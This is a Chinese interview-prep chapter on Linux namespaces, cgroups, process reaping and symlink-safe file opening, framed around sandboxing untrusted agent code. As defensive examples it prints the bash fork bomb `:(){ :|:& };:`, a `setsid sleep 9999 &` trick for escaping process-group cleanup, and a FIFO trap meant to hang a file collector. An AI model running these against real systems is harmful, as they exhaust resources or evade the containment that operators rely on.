# ch02 · Linux 内核隔离与子进程治理

> 覆盖：Linux Namespace（user/pid/net/mnt/ipc）与 Cgroup、User Namespace 非特权容器与 Capability 边界、僵尸/孤儿进程、进程组 PGID 与会话 SID、`PR_SET_CHILD_SUBREAPER` 与 `PR_SET_PDEATHSIG`、`O_NOFOLLOW`/`O_PATH`/`openat2(RESOLVE_BENEATH|RESOLVE_NO_SYMLINKS)`、`tmpfs` 零落盘、沙箱技术谱系对比、容器内嵌套 Bubblewrap 排障（`hostUsers: false` + `procMount: Unmasked` + seccomp/AppArmor）、PGID 复用竞态与 `waitid(P_PID, pgid, WEXITED|WNOWAIT)`、`setsid` 逃逸与 PID ns 零泄漏、工作目录 TOCTOU 防护、不可信归档与 tar.gz 炸弹、三层沙箱与工具池复用选型、`collector` 特权收敛、全链路实战设计与排错、公有云多租户隔离演进。
>
> 简历对应锚点：Agent Platform 三层 Bubblewrap 隔离体系（交互工作区 / 自主 Run / 断网读写分离工具池）；Pod 基线 `hostUsers: false` + `procMount: Unmasked`；`unix.Openat2(RESOLVE_BENEATH|RESOLVE_NO_SYMLINKS)` + `os.OpenRoot` + `/proc/self/fd/<fd>`；`PR_SET_CHILD_SUBREAPER` + `Setpgid` + `Pdeathsig` + `unix.Waitid(P_PID, pgid, WEXITED|WNOWAIT)` + `pgreap.mu`（500 轮压测回收 **P50 1.43 ms**，僵尸/孤儿/句柄零泄漏）；单任务读写分离工具池复用（30 轮检索 **33.8s -> 1.17s**，热调用 **P50 3.5ms**）；一次性任务 `inputs` Two-Pass tar.gz 预检（depth<=32 防 178B 分配 69MB）与 `collector` 采集防篡改。
>
> 答案读法：**加粗句连读就是可背的骨架**；正文按工程师对工程师语域写，通用工程词直接用，领域黑话随用随释；宁可写长讲透，不压缩到失真。
>
> 术语白话速查：
> - **Namespace**：Linux 内核按进程分组隔离全局系统视图（进程树、挂载表、网络栈、用户 ID 等）的机制，决定进程“能看见什么”。
> - **Cgroup（Control Groups）**：Linux 内核按进程组核算并限制物理资源（CPU、内存、PID 数、IO 带宽）的机制，决定进程“最多能用多少”。
> - **User Namespace**：隔离 UID/GID 映射关系的命名空间，允许容器内进程拥有“虚拟 UID 0 与命名空间内 Capability”，但在宿主机上实际对应普通非特权 UID。
> - **Capability**：Linux 把传统 root 超级权限拆分成的 40+ 项细粒度特权（如 `CAP_KILL`、`CAP_DAC_OVERRIDE`、`CAP_SYS_ADMIN`），避免非必要授予完整 root。
> - **Zombie（僵尸）与 Orphan（孤儿）**：子进程已退出但父进程还没 `wait` 回收其退出码就是僵尸；父进程先死了留下还活着的子进程就是孤儿，内核会把孤儿托管给 PID 1 或最近的 Subreaper。
> - **PGID / SID**：进程组 ID（Process Group ID）用于把一整批关联进程一起发信号；会话 ID（Session ID，由 `setsid` 创建）把子进程彻底切进新会话与新进程组，脱离原父进程组控制。
> - **`PR_SET_CHILD_SUBREAPER`**：通过 `prctl` 把当前进程标记为“区域收尸官”，其所有后代进程一旦变成孤儿，不再漂流给系统 PID 1，而是自动过继给该进程统一回收。
> - **`PR_SET_PDEATHSIG`**：让内核在“创建我的那个父**线程**”退出时，给子进程发送指定信号（如 `SIGKILL`）；注意绑定对象是父线程而非父进程，在 Go 多线程模型下极易踩坑。
> - **`openat2(RESOLVE_BENEATH)`**：Linux 5.6+ 提供的目录锚定打开系统调用，由内核 VFS 原子校验路径绝不越出指定 `dirfd` 目录子树，且可彻底禁掉路径中任何符号链接。
> - **`tmpfs`**：纯基于内核 Page Cache / 内存（可选 swap）的临时文件系统，断电或卸载即彻底蒸发，不触碰底层物理磁盘。
> - **Bubblewrap（`bwrap`）**：轻量级非特权 Linux 沙箱启动器，借助 User Namespace + Mount/PID/Net/IPC Namespace 毫秒级拼装极简隔离视图，无需特权守护进程。
> - **`procMount: Unmasked`**：K8s 容器配置项，解除容器运行时默认在 `/proc/acpi`、`/proc/kcore` 等路径上打的只读/遮蔽挂载（maskedPaths），否则容器内嵌套创建新 PID Namespace 挂载全新 `/proc` 会被内核以安全策略拒绝。
> - **`waitid(..., WEXITED|WNOWAIT)`**：只侦测目标进程退出状态但**故意暂不把僵尸从内核进程表里拔掉**的系统调用，目的是“钉住 PID/PGID 不被内核立刻复用”，等彻底清扫完整个进程组后再收尸。
> - **TOCTOU**：Time-Of-Check to Time-Of-Use，检查路径/文件属性与实际打开/操作之间存在竞态窗口，攻击者趁隙替换软链或篡改文件内容。

---

## 2.1 八股题

**Q2.1【八股·L2·云原生】Linux Namespace（`user`/`pid`/`net`/`mnt`/`ipc`）和 Cgroup 各自管什么？两者配合如何构成容器的底层基石？**

- **人话版**：Namespace 管的是**视图隔离（你能看见什么）**，Cgroup 管的是**资源限额（你最多能吃多少）**；容器在 Linux 内核眼里并不是一台虚拟机，本质上就是一个套了多层 Namespace 外壳、塞进 Cgroup 笼子、再叠上 seccomp/AppArmor 系统调用过滤的普通宿主机进程。
- **主线（照这条线讲）**：
  1. **五大核心 Namespace 的隔离边界**：
     - **`mnt`（Mount Namespace）**：隔离挂载点视图。配合 `pivot_root`（比传统 `chroot` 更彻底，把旧根卸载掉防止越狱），让进程以为自己的 `/` 就是镜像 rootfs 或最小沙箱目录，看不到宿主机文件树。
     - **`pid`（PID Namespace）**：隔离进程编号树。子命名空间里第一个进程成为该空间内的 `PID 1`，它看不见宿主机及其他容器的进程；且内核规定一旦子空间的 `PID 1` 退出，内核自动给该 PID Namespace 里的**所有残余进程群发不可捕获的 `SIGKILL`**（这条特性是彻底杜绝后台逃逸进程泄漏的终极杀招）。
     - **`net`（Network Namespace）**：隔离网卡设备、IP、路由表、端口空间、iptables/nftables 规则。新开一个不插 `veth` 网卡的 `net` Namespace，里面只有一个 `lo` 环回口，天然就是内核级绝对断网沙箱。
     - **`ipc`（IPC Namespace）**：隔离 System V 共享内存/信号量/消息队列以及 POSIX 消息队列，防止沙箱进程通过宿主机共享内存偷窥或干扰其他进程。
     - **`user`（User Namespace）**：隔离 UID/GID 和 Capability 权限视图，让普通非特权用户也能安全创建上面这些 Namespace，不用给容器开宿主机 root。
  2. **Cgroup（重点讲 Cgroup v2 统一层级）的四大硬约束**：
     - **CPU**：`cpu.max`（CFS 配额/周期，如 `200000 100000` 限 2 核）与 `cpu.weight`（争抢权重）。
     - **Memory**：`memory.max` 硬上限（超出触发该 cgroup 内的 OOM Killer 而不是把宿主机拖死）与 `memory.high` 软限流回收。
     - **PIDs**：`pids.max` 限制最大线程/进程数，直接把 `fork` 炸弹（`:(){ :|:& };:`）死死按在笼子里。
     - **IO**：`io.max` 限制块设备读写 IOPS 与吞吐带宽，防止恶意进程狂刷磁盘拖垮同节点邻居。
  3. **两者互补缺一不可**：只有 Namespace 没有 Cgroup，沙箱里一个 `while(1) malloc()` 或 fork 炸弹一秒打崩整台宿主机；只有 Cgroup 没有 Namespace，进程虽然吃不爆机器，却能直接 `cat /etc/shadow` 或 `kill` 同机其他业务进程。
- **补充弹药（追问再掏）**：
  - **Cgroup v2 相比 v1 的两个关键改进**：① 从“按资源类型拆成多棵树”改成“单一统一进程树”，一个进程只属于一个 cgroup，解决了 v1 里回写页（writeback IO）归属错乱的问题；② 新增 **PSI（Pressure Stall Information）** 精确量化 CPU/内存/IO 争抢等待占比，以及更完善的无特权子树委派（delegation）。
  - **项目真值锚点**：Agent Platform 的三层 Bubblewrap 沙箱正是把 Namespace 当成按需组合的积木——交互态工作区保留网络以便拉包调 API，但用 `mnt` + `tmpfs` 遮盖敏感凭据；工具池则强制加上 `--unshare-net --unshare-ipc --unshare-pid --disable-userns`，把不可信代码检索工具锁死在“看不见外网、看不见外部进程、打不开共享内存、且不能再套娃建 User Namespace”的最小空间里。
  - **还有哪些常被忽略的 Namespace**：`uts`（主机名/域名）、`cgroup`（隐藏宿主机 cgroup 路径）、`time`（Linux 5.6+ 隔离单调时钟/开机时间）。
- **及格线 / 加分 / 红旗**：
  - **及格线**：清晰说出 Namespace 管隔离、Cgroup 管限额，准确列出 5 个核心 Namespace 和 CPU/Mem/PIDs 限额的作用。
  - **加分**：点出 PID Namespace 中 `PID 1` 退出内核群发 `SIGKILL` 的特性、`pivot_root` 与 `chroot` 的差异、以及 Cgroup v2 统一树架构和 `pids.max` 防 fork 炸弹。
  - **红旗**：把容器说成“共享部分硬件的轻量虚拟机”，或者分不清“看不到进程（PID ns）”和“不能 fork 太多进程（Cgroup `pids.max`）”。

**Q2.2【八股·L3·安全】User Namespace 非特权容器是怎么工作的？UID/GID 映射的原理是什么，容器里的 `CAP_SYS_ADMIN` 为什么不等于宿主机 root？**

- **人话版**：User Namespace 就像给进程发了一张“局部影帝身份证”——内核通过 `/proc/<pid>/uid_map` 把容器里的 UID 0 翻译成宿主机上一个毫无特权的普通 UID（比如 `100000`）；在这个新空间里进程拿着全套 `CAP_SYS_ADMIN` 权限去 `mount`、`unshare`，但一旦试图触碰不属于自己这个 User Namespace 的宿主机文件或全局内核资源，内核鉴权直接拒之门外。
- **主线（照这条线讲）**：
  1. **UID/GID 映射表的底层机制**：每个 User Namespace 创建后，由父空间向 `/proc/<pid>/uid_map` 和 `gid_map` 写入三元组 `<空间内起始UID> <宿主机起始UID> <长度>`（例如 `0 100000 65536`）。当容器内进程以 UID 0 写文件时，内核 VFS 写入磁盘 inode 的真实所有者是宿主机的 `100000`；当它访问宿主机 `root (UID 0)` 拥有的文件（如 `/etc/shadow`）时，因为宿主机 UID 0 根本不在映射范围内，内核将其识别为 `overflowuid`（通常是 `65534/nobody`），权限直接降到底。
  2. **为什么容器内有 `CAP_SYS_ADMIN` 却动不了宿主机**：Linux 内核从 3.8 引入 User Namespace 后，把每一项资源（Mount Namespace、Network Namespace、Socket、文件 inode）都绑定了一个“所属 User Namespace（`owning user_ns`）”。进程调用特权 syscall 时，内核执行 `ns_capable(target_ns, cap)` 而不是老式的全局 `capable(cap)`：
     - 进程对其**自己新建的** `mnt`/`net`/`pid` Namespace 拥有 `CAP_SYS_ADMIN`，所以它可以自由做 `bind mount`、挂 `tmpfs`、建虚拟网卡（这就是 Bubblewrap 非特权运行的核心原理！）；
     - 但面对宿主机根命名空间（`init_user_ns`）里的真实网卡、宿主机磁盘块设备、加载内核模块（`CAP_SYS_MODULE`）、修改宿主机全局 sysctl 时，进程在 `init_user_ns` 里没有任何 Capability，全部返回 `EPERM`。
  3. **User Namespace 的真实安全局限（不能神话它）**：
     - **扩大内核攻击面**：原本只有宿主机 root 才能触达的复杂内核代码路径（如 netfilter/iptables、overlayfs、某些文件系统挂载、io_uring/bpf 等）现在普通用户建一个 User Namespace 就能调用，历史上大量 Linux 内核提权 CVE（如 Dirty Pipe 之外的多起 `nf_tables`、OverlayFS 漏洞）都是借道非特权 User Namespace 触发的。
     - **防御纵深**：因此高安全沙箱里常做两手准备——外层允许启动器（如 `bwrap`）借 User Namespace 搭好隔离架子，搭完后立刻给内部运行不可信代码的子进程加上 **`--disable-userns`**（或 seccomp 禁止 `unshare`/`clone(CLONE_NEWUSER)`），严禁不可信代码自己再“套娃”创建新的 User Namespace 去探测内核漏洞！
- **补充弹药（追问再掏）**：
  - **项目真值锚点**：在 Agent Platform 中，Pod 层面启用了 K8s 1.30+ 的 **`hostUsers: false`**（让整个 Pod 运行在独立 User Namespace 中，与宿主机 UID 彻底错开）；而在最严苛的断网工具池沙箱里，Bubblewrap 启动完隔离后显式传递 **`--disable-userns`**，正好落地了“用 User Namespace 建墙，再把建墙的梯子从里面抽掉”的纵深防御。
  - **UID 映射只写一次的硬约束**：内核规定 `/proc/<pid>/uid_map` 在一个 User Namespace 生命周期内只能写入一次，写完即不可修改；且无特权进程只能把自己当前 UID 映射成容器内任意单 UID（比如 `0 1000 1`），要映射 65536 段连续 UID 必须依赖宿主机配置的 `newuidmap`（带 `CAP_SETUID`）和 `/etc/subuid`。
- **及格线 / 加分 / 红旗**：
  - **及格线**：说清 `uid_map` 映射原理（容器内 UID 0 对应宿主机高段普通 UID），以及 `ns_capable` 限制 Capability 只在自身拥有的 Namespace 生效、对 `init_user_ns` 无效。
  - **加分**：能点出 User Namespace 反而会**扩大内核提权漏洞暴露面**的硬币另一面，以及为什么沙箱内部要配 `--disable-userns` 或 seccomp 拦截嵌套 `CLONE_NEWUSER`。
  - **红旗**：认为“只要开了 User Namespace 就绝对不可能容器逃逸”（内核本身仍有 0-day 攻击面），或者以为容器内 UID 0 拥有宿主机全部 root 能力。

**Q2.3【八股·L2·Go后端】僵尸进程（Zombie）和孤儿进程（Orphan）分别怎么产生？各自有什么真实危害，内核怎么处理它们？**

- **人话版**：僵尸是“**儿子死了，老子还活着但一直不来收尸（调 `wait`/`waitpid`）**”，内核被迫留着它的进程表项保存退出码；孤儿是“**老子先死了，儿子还活着**”，内核会自动把它过继给 PID 1 或最近的 Subreaper。僵尸多了会把系统 PID 耗尽、锁死进程槽；孤儿多了如果没被正确收编清理，会变成后台偷偷吃光 CPU/内存甚至占着文件锁的幽灵进程。
- **主线（照这条线讲）**：
  1. **僵尸进程（`Z` / `<defunct>`）的成因与内核状态**：子进程调用 `exit()` 退出后，内核已经释放了它绝大部分资源——**用户态内存页全释放了、打开的文件描述符（fd）全关了、代码段数据段全清了**；唯独保留着 `task_struct` 里的极小一条元数据（PID、退出码 `exit_status`、CPU 资源统计 `rusage`），并向父进程发 `SIGCHLD`。只要父进程既不调用 `wait/waitpid/waitid`，也没设 `SIGCHLD` 为 `SIG_IGN`（或 `SA_NOCLDWAIT`），这个 `<defunct>` 记录就会一直死赖在内核进程表里。
  2. **僵尸进程的真实危害（别瞎说“僵尸吃很多内存”）**：单个僵尸几乎不占用户内存，也**杀不死**（你对它 `kill -9` 毫无意义，它本来就是死的，只能杀掉它不负责任的父进程让它变孤儿被 PID 1 收尸）。它的真实杀伤力有两处：
     - **耗尽 PID 资源**：耗光系统 `pid_max` 或容器 Cgroup 的 `pids.max` 后，整个容器/节点再也 `fork` 不出任何新进程（连 `bash`、`kubectl exec` 都会报 `Resource temporarily unavailable`）；
     - **连带阻塞上层槽位与 PGID 复用**：在 Go 服务里如果 `cmd.Start()` 后忘了 `cmd.Wait()`，不但出僵尸，连带标准输出管道的读协程和业务并发槽位也会一直挂着。
  3. **孤儿进程的成因与收养链**：父进程退出时，内核遍历它的所有存活子进程，沿着祖先进程链向上找**最近一个设置了 `PR_SET_CHILD_SUBREAPER` 的祖先**；如果一路找到当前 PID Namespace 的根还没找到，就统一过继给该命名空间的 **`PID 1`**。
  4. **容器里 PID 1 不会收尸的经典事故**：宿主机上的 `systemd`/`init` 天生会循环 `waitpid(-1, ...)` 给全系统孤儿收尸；但在容器里，如果你直接把业务脚本、Java 或没写 `SIGCHLD` 回收循环的 Go 程序当成 `ENTRYPOINT`（成为容器内 `PID 1`），它根本不会去 `wait` 那些莫名其妙过继来的孙子孤儿进程——结果容器里孤儿一退出，全部堆积成永久僵尸！这也是为什么容器常配 `tini`、`dumb-init` 或像 `docker run --init` 来当 PID 1。
- **补充弹药（追问再掏）**：
  - **为什么在 Go 里不能随便把 `SIGCHLD` 设成 `SIG_IGN` 来偷懒防僵尸**：一旦忽略 `SIGCHLD`，内核自动丢弃所有子进程退出状态，`os/exec` 的 `cmd.Wait()` 会直接报 `ECHILD`（`no child processes`），让你彻底拿不到子进程真实的 exit code，破坏所有依赖退出码判断任务成败的逻辑。
  - **项目真值锚点**：在 Agent Platform 的 Worker 执行层，启动器进程主动设置 `PR_SET_CHILD_SUBREAPER`（收编所有脱离直接父子关系的孙子孤儿）+ 为每个隔离沙箱开独立 PID Namespace + `waitid(WNOWAIT)` 精准清扫，在 **500 轮高强度压测** 下实现僵尸、孤儿、fd 全部 **零泄漏**。
- **及格线 / 加分 / 红旗**：
  - **及格线**：清晰区分僵尸（子死父不 wait）与孤儿（父死子活被收养），指出僵尸杀不死、消耗 PID/`pids.max`，以及容器自定义 PID 1 忘收孤儿的坑。
  - **加分**：准确纠正“僵尸占大量用户内存”的误区（内存和 fd 早释了，留的是 `task_struct` 退出记录），说出 `PR_SET_CHILD_SUBREAPER` 截胡收养链的机制，以及为何不能用 `SIG_IGN` 逃避 `wait`。
  - **红旗**：说“发现僵尸进程直接 `kill -9 <zombie_pid>` 就能清掉”，或者说“僵尸进程会吃光机器内存和打开文件句柄”。

**Q2.4【八股·L2·Go后端】进程组（PGID）和会话（SID / `setsid`）是什么关系？`kill(-pgid, SIGKILL)` 怎么工作，为什么它挡不住所有子进程？**

- **人话版**：进程组是“同一批作业的打包标签”，会话是“一个终端登录下的若干进程组集合”；给子进程开新进程组（`Setpgid: true`）后，发 `kill(-pgid, SIGKILL)` 能把同组里所有后代一锅端，但只要里面有个狡猾的子进程自己调一次 `setsid()` 或 `setpgid(0, 0)` 跳槽出去另立门户，这招立刻失效，它会彻底逃出追杀继续在后台狂跑。
- **主线（照这条线讲）**：
  1. **三层层级关系（PID → PGID → SID）**：
     - **进程组（PGID）**：由一个或多个进程组成，组长（leader）的 `PGID == PID`。子进程默认 `fork` 继承父进程的 PGID。Shell 里跑一条管道 `cat a | grep b | wc -l` 时，三个进程就在同一个进程组里，按 `Ctrl+C` 终端驱动发 `SIGINT` 给前台进程组，三个一起停。
     - **会话（SID）**：由一个或多个进程组组成，通常关联一个控制终端。非进程组组长的进程调用 `setsid()` 后，会脱离原会话与原进程组、创立一个全新会话（`SID = PID`）并成为该会话里唯一新进程组的组长（`PGID = PID`），同时剥离控制终端——这正是传统 Linux 守护进程（daemon，双 fork + `setsid`）的标准写法。
  2. **`kill(-pgid, SIGKILL)` 的工作方式**：Linux 的 `kill(pid, sig)` 在传入**负数 `-pgid`**（且 `pgid > 1`）时，内核遍历当前 PID Namespace 中所有 `pgid` 等于该值的进程，批量投递信号。Go 里标准做法是在 `exec.Command` 的 `SysProcAttr` 里设 `Setpgid: true`（让子进程成为新组长，`pgid == child.Pid`），超时或取消时调用 `syscall.Kill(-cmd.Process.Pid, syscall.SIGKILL)`，比 `cmd.Process.Kill()`（只杀直接子进程，不管孙子进程）靠谱得多。
  3. **为什么 `kill(-pgid, SIGKILL)` 挡不住所有逃逸子进程（三大漏洞）**：
     - **漏洞 1：子进程主动 `setsid()` 或 `setpgid(0, 0)` 换组**。例如 Agent 跑的脚本里启动了后台 daemon（`nohup`、`setsid ...`、Docker/Node/Python 某些工具链自动建新进程组），它的 PGID 已经变成新值了，`kill(-old_pgid, SIGKILL)` 完全打不到它！
     - **漏洞 2：竞态窗口内 `fork` 出新组**。在发 `SIGKILL` 之前或 `exec` 启动瞬间，子进程已经派生并换组。
     - **漏洞 3：PGID 复用误杀（更致命）**。如果父进程先 `waitpid` 把组长收尸了，哪怕组里还有孙子活着，内核也可能把刚回收的那个数字 PID 立刻分给一个毫不相干的新进程；你再发 `kill(-pgid, SIGKILL)` 就可能错杀无辜（详见 Q2.10）。
  4. **如何从根上堵死换组逃逸**：仅靠 PGID 是用户态“君子协定”，要强制管住调 `setsid` 的不可信代码，必须上内核硬边界——**独立 PID Namespace**（杀掉命名空间 `PID 1`，内核无视 PGID/SID 团灭内部所有进程）或 **Cgroup v2 `cgroup.kill`**（往专属任务 cgroup 写 `1`，内核原子杀光该 cgroup 内全部进程）。
- **补充弹药（追问再掏）**：
  - **小心 `kill(-1, SIGKILL)` 的灭霸事故**：如果代码里有 bug，把未初始化的 `pgid = 0` 或错误值 `-1` 传进了 `kill`，`kill(0, sig)` 会打向调用者自己的整个进程组，而 `kill(-1, sig)` 会给**当前用户有权限杀的所有进程**群发 `SIGKILL`——发负数信号前务必做 `if pgid > 1` 防呆断言！
  - **项目真值锚点**：Agent Platform 在进程治理上采用“双重保险”——普通层用 `Setpgid: true` + `waitid(WNOWAIT)` 管同组进程，硬隔离层直接套 Bubblewrap 独立 PID Namespace + `--die-with-parent`，哪怕不可信 Agent 脚本里故意写 `setsid sleep 9999 &` 试图逃逸，主进程退出瞬间整棵 PID Namespace 被内核直接清空，500 轮实测零残留。
- **及格线 / 加分 / 红旗**：
  - **及格线**：讲清 PGID/SID 层级、`Setpgid: true` + `kill(-pgid, SIGKILL)` 的用法，以及子进程调 `setsid()`/`setpgid()` 会直接绕过进程组清理。
  - **加分**：提到 `pgid > 1` 防 `kill(-1)` / `kill(0)` 误杀自己的防呆边界，以及用独立 PID Namespace 或 Cgroup v2 `cgroup.kill` 彻底封堵 `setsid` 逃逸。
  - **红旗**：以为在 Go 里设了 `Setpgid: true` 再 `kill(-pid, SIGKILL)` 就能保证 100% 杀干净所有子孙进程。

**Q2.5【八股·L3·安全】`PR_SET_CHILD_SUBREAPER` 和 `PR_SET_PDEATHSIG` 各自解决什么问题？为什么在 Go 里用 `Pdeathsig` 经常踩“线程退出触发误杀”的坑？**

- **人话版**：`PR_SET_CHILD_SUBREAPER` 是给**父进程**装的“孤儿拦截网”，防止孙子进程父死后逃给系统 PID 1 失控；`PR_SET_PDEATHSIG` 是给**子进程**绑的“同归于尽项圈”，父亡子死；但 Linux 内核里 `Pdeathsig` 绑死的不是“父进程”，而是**执行 `fork` 的那个 OS 线程（M）**——Go 运行时随时会把阻塞/闲置的 M 销毁掉，一旦那个 M 退出，明明 Go 主进程还活蹦乱跳，内核照样立刻把子进程毙了！
- **主线（照这条线讲）**：
  1. **`PR_SET_CHILD_SUBREAPER`（收编孤儿链）**：
     - 进程调用 `prctl(PR_SET_CHILD_SUBREAPER, 1)` 后，就变成子树里的“本地 init”。哪怕它的直接子进程派生了孙子进程后自己先崩了，孙子进程变成孤儿后不会飘到系统 PID 1，而是自动把 PPID 改成这个 Subreaper 进程。
     - **核心价值**：让工作进程管理框架（如 Worker 宿主管家）能始终追踪并 `wait` 自己名下所有后代，彻底避免“孙子变成不可见僵尸/后台漂流进程”；注意它只管回收与收养，**不负责主动杀死孤儿**，且该属性**不会被子进程继承**。
  2. **`PR_SET_PDEATHSIG`（父亡自毁项圈）**：
     - 子进程在 `fork` 之后、`exec` 之前设置 `prctl(PR_SET_PDEATHSIG, SIGKILL)`（在 Go 里对应 `SysProcAttr.Pdeathsig = syscall.SIGKILL`）。一旦父方意外崩溃（哪怕是被 `kill -9` 强杀来不及跑任何 `defer` 清理代码），内核直接向子进程发 `SIGKILL`，兜底防止父进程暴毙后留下满地跑的失控子进程。
     - **经典竞态窗口**：从 `fork` 返回到执行 `prctl(PR_SET_PDEATHSIG)` 之间存在极小时间窗——如果父方恰好在这一瞬间已经死了，子进程设完 `Pdeathsig` 后永远收不到信号。严谨做法（Go 标准库 `syscall/exec_linux.go` 已内置处理）是设完 `Pdeathsig` 立刻检查一次 `getppid()` 是否还等于记录的原父 PID，不等就立刻自杀。
  3. **Go 语言中使用 `Pdeathsig` 最著名的血坑——“绑定父线程而非父进程”**：
     - Linux 内核的 `PR_SET_PDEATHSIG` 实际挂在父 **task（即内核线程 TID / Go 的 M）** 上，而不是线程组（TGID / 整个进程）。
     - 在 Go 的 GMP 调度里，你的 goroutine 调 `cmd.Start()` 时，正好落在线程 M7 上执行了 `clone/fork`。子进程一启动，它的 `Pdeathsig` 就钉死在了 **M7 的生命周期** 上！
     - 什么时候 M7 会死？只要 M7 之前调用过 `runtime.LockOSThread()`（或 cgo 场景、或 Go 1.10+ 某些线程锁定后 goroutine 退出时未解锁——Go runtime 故意直接销毁该 OS 线程防脏线程态污染池子），哪怕你的 Go 进程完全健康，只要 M7 一退出，内核立刻给子进程砸下 `SIGKILL`！子进程莫名其妙死于 `signal: killed`，日志里一点报错都没有。
  4. **正确避坑姿势**：
     - 如果父进程是 Go 且要给长期运行的子进程挂 `Pdeathsig`，必须把 `cmd.Start()` 放进一个专门 `runtime.LockOSThread()` 的常驻监控 goroutine 里（确保该 M 在子进程存活期间绝不退出），或者只在 `cmd.Start()` 到 `cmd.Wait()` 全程都在同一个 `LockOSThread()` 的 goroutine 里执行（跑完才解锁退出）；
     - 另一条更稳的互补路径是借助 **无名管道（pipe EOF）** 或 **Bubblewrap `--die-with-parent`**（启动器本身做单线程阻塞或专职盯住父端 fd 关闭），不把全部身家押在易飘移的 Go 线程池 M 上。
- **补充弹药（追问再掏）**：
  - **`Pdeathsig` 跨 SUID / 文件能力失效边界**：如果子进程 `exec` 了一个设置了 SUID/SGID 位或带文件 Capability 的二进制程序，出于安全考量（防低权限父进程通过信号干扰特权程序），内核会在 `execve` 时**自动清零 `Pdeathsig`**！
  - **项目真值锚点**：Agent Platform 的隔离执行器同时组合了 `PR_SET_CHILD_SUBREAPER` + `Setpgid` + `Pdeathsig` + PID Namespace + `waitid(WNOWAIT)`。`Pdeathsig` 负责兜底“控制进程本身被 OOM 或 `SIGKILL` 瞬间秒杀”的极端场景，同时通过独立的生命周期管理线程和 PID Namespace 规避 Go 线程漂移误杀与孙子逃逸。
- **及格线 / 加分 / 红旗**：
  - **及格线**：准确区分 Subreaper（收养后代孤儿防漂流）和 Pdeathsig（父亡发信号自毁），并能说出 Linux `Pdeathsig` 绑定的是父线程而非父进程、在 Go 里会因 M 退出导致误杀。
  - **加分**：讲出 `fork` 到 `prctl` 之间检查 `getppid()` 防竞态、Go 里用 `runtime.LockOSThread()` 固定发车线程直至 `Wait` 完成、以及 SUID 程序会清空 `Pdeathsig`。
  - **红旗**：在 Go 的普通 HTTP Handler goroutine 里随手设 `Pdeathsig: SIGKILL` 启动后台长任务，完全不知道线程退出会随机秒杀健康子进程。

**Q2.6【八股·L3·安全】`O_NOFOLLOW`、`O_PATH` 和 `openat2(RESOLVE_BENEATH|RESOLVE_NO_SYMLINKS)` 如何在内核层面彻底防路径穿越与符号链接跟随？**

- **人话版**：这三个系统调用特性是内核文件安全的三层递进——`O_NOFOLLOW` 只拦路径**最后一段**不是软链，但拦不住中间目录是软链；`O_PATH` 让你安全拿到一个“只指代位置、绝不触发设备/FIFO 副作用”的目录句柄；而 Linux 5.6+ 的 `openat2(RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS)` 则是终极形态，由内核 VFS 一次性沿整条路径逐段锁死，既禁止越出根 `dirfd`，又禁止路径里任何一节出现符号链接。
- **主线（照这条线讲）**：
  1. **`O_NOFOLLOW` 的局限（只管最后一公里）**：
     - `open("/sandbox/a/b/file.txt", O_RDONLY | O_NOFOLLOW)` 只保证最后的 `file.txt` 本身不是符号链接（如果是，返回 `ELOOP`）。
     - **致命盲区**：如果中间目录 `a` 或 `b` 是指向 `/etc` 的软链，`O_NOFOLLOW` 照样顺着 `a` 穿到 `/etc/file.txt` 里去了！在 Linux 5.6 以前，为了彻底防中间段软链，程序员不得不把路径按 `/` 拆开，一层一层循环执行 `openat(curfd, segment, O_RDONLY|O_DIRECTORY|O_NOFOLLOW)` 走完整个目录树。
  2. **`O_PATH` 的独特价值（只锚定位置，不触发打开副作用）**：
     - 普通 `open` 如果撞上不可信目录里的命名管道（FIFO），会直接阻塞卡死；撞上特殊设备节点还可能触发驱动副作用；或者你只有目录的 `x`（traverse）权限没有 `r` 权限导致普通 `open` 失败。
     - 传 `O_PATH`（通常配 `O_NOFOLLOW`）时，内核只完成路径解析并返回一个锚定该 inode 的文件描述符，**不实际打开底层设备或阻塞在 FIFO 上**。这个 `fd` 不能 `read/write`，但可以合法传给 `fstat()`（核验 inode 与文件类型）、`openat()`（作为下一级基准 `dirfd`），或通过 `/proc/self/fd/<fd>` 重新以安全权限打开。
  3. **`openat2(dirfd, path, &open_how)`（Linux 5.6+ 的原子终极防线）**：
     - 它把原本需要用户态写几十行逐段 `openat` 循环的逻辑直接沉进内核 `struct open_how.resolve` 位掩码里，单次 syscall 原子完成：
       - **`RESOLVE_BENEATH`**：严禁路径解析在任何一步跳出 `dirfd` 所代表的目录子树（包括开头的 `/`、向上越界的 `..`、或者解析结果落到 `dirfd` 之外的软链），越界直接返回 `EXDEV`。
       - **`RESOLVE_NO_SYMLINKS`**：整条路径的**每一段分量**（包括所有中间目录和末端文件）都不允许遇到符号链接，一撞见立刻返回 `ELOOP`，连指向沙箱内部的合法软链也一刀切拒掉，安全面最窄最干净。
       - **`RESOLVE_NO_MAGICLINKS`**：同时封死 `/proc/<pid>/fd/N`、`/proc/<pid>/root` 这类内核“魔法链接”（它们虽然 `lstat` 看起来像软链，但底层走 `nd_jump_link` 直接瞬移，普通软链检查容易漏防）。
       - **`RESOLVE_NO_XDEV`**：可选加码，禁止路径跨越挂载点边界（防踩进沙箱内挂载的特殊文件系统）。
- **补充弹药（追问再掏）**：
  - **项目真值锚点**：Agent Platform 在处理不可信工作区路径打开与采集时，直接组合使用了 `unix.Openat2`（`RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS`）以及 Go 1.24+ `os.OpenRoot`；这样既不用怕中间目录被恶意 Agent 替换成软链，也不怕采集器在检查和读取的微秒间隙遭遇 TOCTOU 掉包。
  - **怎么防不可信目录里的 FIFO 卡死收集器**：如果不可信沙箱在工作区里 `mkfifo evil.log`，采集器直接 `os.Open("evil.log")` 就会因为没有写端而永久阻塞在 `open()` 系统调用里！组合 `O_NONBLOCK` 打开后立刻 `fstat(fd)` 检查 `Mode().IsRegular()`（拒绝 FIFO、Socket、设备节点），或者先 `O_PATH | O_NOFOLLOW` + `fstat` 确认是普通文件再处理，能彻底防住这种低级却致命的 DoS。
- **及格线 / 加分 / 红旗**：
  - **及格线**：准确指出 `O_NOFOLLOW` 只检最后一段不检中间目录，讲清 `openat2` 的 `RESOLVE_BENEATH`（不越 `dirfd`）和 `RESOLVE_NO_SYMLINKS`（全程禁软链）由内核原子执行。
  - **加分**：讲清 `O_PATH` 不触发 FIFO 阻塞与设备打开副作用的用法，以及 `RESOLVE_NO_MAGICLINKS` 对 `/proc/self/fd` 瞬移的防护。
  - **红旗**：以为在 `open()` 里加上 `O_NOFOLLOW` 就能彻底防住路径里所有符号链接穿越。

